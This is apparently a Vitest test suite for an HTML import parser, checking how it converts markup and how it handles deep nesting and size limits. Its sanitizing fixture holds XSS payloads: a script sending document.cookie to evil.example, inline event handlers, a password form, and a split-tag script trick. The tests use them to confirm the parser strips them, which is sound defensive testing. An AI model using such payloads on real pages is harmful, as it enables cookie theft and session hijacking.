import { describe, expect, it } from "vitest";
import {
  decodeEntities,
  parseHtml,
} from "../../../apps/api/src/page-import/html-parser";
import { htmlToDocument } from "../../../apps/api/src/page-import/html-to-document";
import { hrefsOf, marked, nodesOf, textOf, typesOf } from "./doc-helpers";

const of = (html: string) => htmlToDocument(html).document;

describe("htmlToDocument", () => {
  it("reads the title and drops the heading that repeats it", () => {
    const { title, document } = htmlToDocument(
      "<html><head><title>Team guide</title></head><body><h1>Team guide</h1><p>Hi</p></body></html>",
    );
    expect(title).toBe("Team guide");
    expect(typesOf(document)).toEqual(["doc", "paragraph", "text"]);
  });

  it("uses the first heading when the file has no title", () => {
    const { title, document } = htmlToDocument("<h1>Only heading</h1><p>x</p>");
    expect(title).toBe("Only heading");
    expect(document.content).toHaveLength(1);
  });

  it("converts headings, paragraphs and inline marks", () => {
    const document = of(
      "<h2>Two</h2><h6>Six</h6><p>a <strong>b</strong> <em>c</em> <u>d</u> <del>e</del> <code>f</code><br>g</p>",
    );
    expect(document.content?.map((node) => node.type)).toEqual([
      "heading",
      "heading",
      "paragraph",
    ]);
    expect(document.content?.[0]?.attrs?.level).toBe(2);
    expect(document.content?.[1]?.attrs?.level).toBe(6);
    expect(marked(document, "bold")).toEqual(["b"]);
    expect(marked(document, "italic")).toEqual(["c"]);
    expect(marked(document, "underline")).toEqual(["d"]);
    expect(marked(document, "strike")).toEqual(["e"]);
    expect(marked(document, "code")).toEqual(["f"]);
    expect(typesOf(document)).toContain("hardBreak");
  });

  it("converts nested, numbered and task lists", () => {
    const document = of(`
      <ul><li>one</li><li>two<ol start="4"><li>four</li></ol></li></ul>
      <ul class="contains-task-list">
        <li><input type="checkbox" checked> done</li>
        <li><input type="checkbox"> open</li>
      </ul>`);
    const [bullets, tasks] = document.content ?? [];
    expect(bullets?.type).toBe("bulletList");
    expect(bullets?.content).toHaveLength(2);
    const numbered = nodesOf(document).find(
      (node) => node.type === "orderedList",
    );
    expect(numbered?.attrs?.start).toBe(4);
    expect(tasks?.type).toBe("taskList");
    expect(tasks?.content?.map((item) => item.attrs?.checked)).toEqual([
      true,
      false,
    ]);
    expect(tasks?.content?.map((item) => textOf(item).trim())).toEqual([
      "done",
      "open",
    ]);
  });

  it("converts tables with a header row", () => {
    const document = of(
      "<table><thead><tr><th>Name</th><th>Role</th></tr></thead><tbody><tr><td>Ada</td><td colspan='2'><b>Lead</b></td></tr></tbody></table>",
    );
    const table = document.content?.[0];
    expect(table?.type).toBe("table");
    const [head, row] = table?.content ?? [];
    expect(head?.content?.map((cell) => cell.type)).toEqual([
      "tableHeader",
      "tableHeader",
    ]);
    expect(row?.content?.map((cell) => cell.type)).toEqual([
      "tableCell",
      "tableCell",
    ]);
    expect(row?.content?.[1]?.attrs?.colspan).toBe(2);
    expect(marked(document, "bold")).toEqual(["Lead"]);
  });

  it("keeps code blocks as written, with their language", () => {
    const document = of(
      '<pre><code class="language-ts">const a = 1;\n  if (a &lt; 2) {}\n</code></pre>',
    );
    const block = document.content?.[0];
    expect(block?.type).toBe("codeBlock");
    expect(block?.attrs?.language).toBe("ts");
    expect(textOf(block ?? {})).toBe("const a = 1;\n  if (a < 2) {}");
  });

  it("converts quotes, rules, links and pictures", () => {
    const document = of(
      '<blockquote><p>said</p></blockquote><hr><p><a href="other.html">other</a></p><p>before <img src="a.png" alt="A"> after</p>',
    );
    expect(document.content?.map((node) => node.type)).toEqual([
      "blockquote",
      "horizontalRule",
      "paragraph",
      "paragraph",
      "image",
      "paragraph",
    ]);
    expect(hrefsOf(document)).toEqual(["other.html"]);
    const image = nodesOf(document).find((node) => node.type === "image");
    expect(image?.attrs).toMatchObject({ src: "a.png", alt: "A" });
  });

  describe("sanitizing", () => {
    const hostile = `
      <html><head>
        <style>body { background: url(https://evil.example/x) }</style>
        <script>fetch("https://evil.example/" + document.cookie)</script>
        <link rel="stylesheet" href="https://evil.example/a.css">
        <meta http-equiv="refresh" content="0;url=https://evil.example">
      </head>
      <body onload="steal()">
        <p onclick="steal()" style="position:fixed" id="x">Safe <b onmouseover="steal()">text</b></p>
        <script type="text/javascript">steal()</script>
        <SCRIPT>steal()</SCRIPT>
        <iframe src="https://evil.example/frame"></iframe>
        <object data="evil.swf"></object><embed src="evil.swf">
        <svg onload="steal()"><script>steal()</script><text>drawn</text></svg>
        <form action="https://evil.example"><input name="password"><button>Go</button></form>
        <noscript><p>hidden steal()</p></noscript>
        <template><p>templated steal()</p></template>
        <a href="https://example.com" onclick="steal()" target="_top">link</a>
      </body></html>`;

    it("drops scripts, styles, frames, embeds and forms", () => {
      const document = of(hostile);
      const allowed = new Set([
        "doc",
        "paragraph",
        "text",
        "heading",
        "hardBreak",
      ]);
      for (const type of typesOf(document)) expect(allowed).toContain(type);
      const text = textOf(document);
      expect(text).toContain("Safe text");
      expect(text).not.toMatch(/steal|evil\.example|background|drawn/);
    });

    it("keeps no attribute it does not know", () => {
      const serialized = JSON.stringify(of(hostile));
      expect(serialized).not.toMatch(
        /onclick|onload|onmouseover|style|position|_top|password/,
      );
      // Only the address of a link survives; the importer checks it later.
      expect(hrefsOf(of(hostile))).toEqual(["https://example.com"]);
    });

    it("reads a tag split to hide a script as text, not as a script", () => {
      const document = of("<p>a</p><scr<script>ipt>steal()</scr</script>ipt>");
      for (const type of typesOf(document)) {
        expect(["doc", "paragraph", "text"]).toContain(type);
      }
    });

    it("never treats text as markup after decoding entities", () => {
      const document = of("<p>&lt;script&gt;steal()&lt;/script&gt;</p>");
      expect(typesOf(document)).toEqual(["doc", "paragraph", "text"]);
      expect(textOf(document)).toBe("<script>steal()</script>");
    });
  });

  describe("limits", () => {
    it("survives very deep nesting", () => {
      const html = `${"<div>".repeat(5000)}deep${"</div>".repeat(5000)}`;
      expect(textOf(of(html))).toContain("deep");
    });

    it("survives very deep lists and quotes", () => {
      const html = `${"<blockquote><ul><li>".repeat(400)}deep`;
      expect(() => of(html)).not.toThrow();
    });

    it("stops building nodes past its limit", () => {
      const root = parseHtml("<i>x</i>".repeat(150_000));
      let count = 0;
      const walk = (node: { children?: unknown[] }) => {
        count += 1;
        for (const child of node.children ?? []) {
          walk(child as { children?: unknown[] });
        }
      };
      walk(root);
      expect(count).toBeLessThanOrEqual(200_001);
    });

    it("reads unclosed and misnested markup without failing", () => {
      const document = of("<p>one<p>two<b>bold<i>both</b>tail</i><li>stray");
      expect(textOf(document)).toContain("one");
      expect(textOf(document)).toContain("stray");
    });

    it("parses a long run of open brackets in linear time", () => {
      const started = Date.now();
      of(`${"<".repeat(200_000)}${"<script".repeat(20_000)}`);
      expect(Date.now() - started).toBeLessThan(5000);
    });
  });
});

describe("decodeEntities", () => {
  it("decodes named and numeric entities", () => {
    expect(
      decodeEntities("a &amp; b &lt;c&gt; &quot;d&quot; &#39;e&#x27;"),
    ).toBe("a & b <c> \"d\" 'e'");
    expect(decodeEntities("&nbsp;&copy;&#8212;")).toBe(" ©—");
  });

  it("leaves unknown and broken entities as text", () => {
    expect(decodeEntities("&nope; &#xZZ; & alone")).toBe(
      "&nope; &#xZZ; & alone",
    );
    // Out of range code points never become characters.
    expect(decodeEntities("&#1114112;&#0;")).not.toContain(
      String.fromCharCode(0),
    );
  });
});
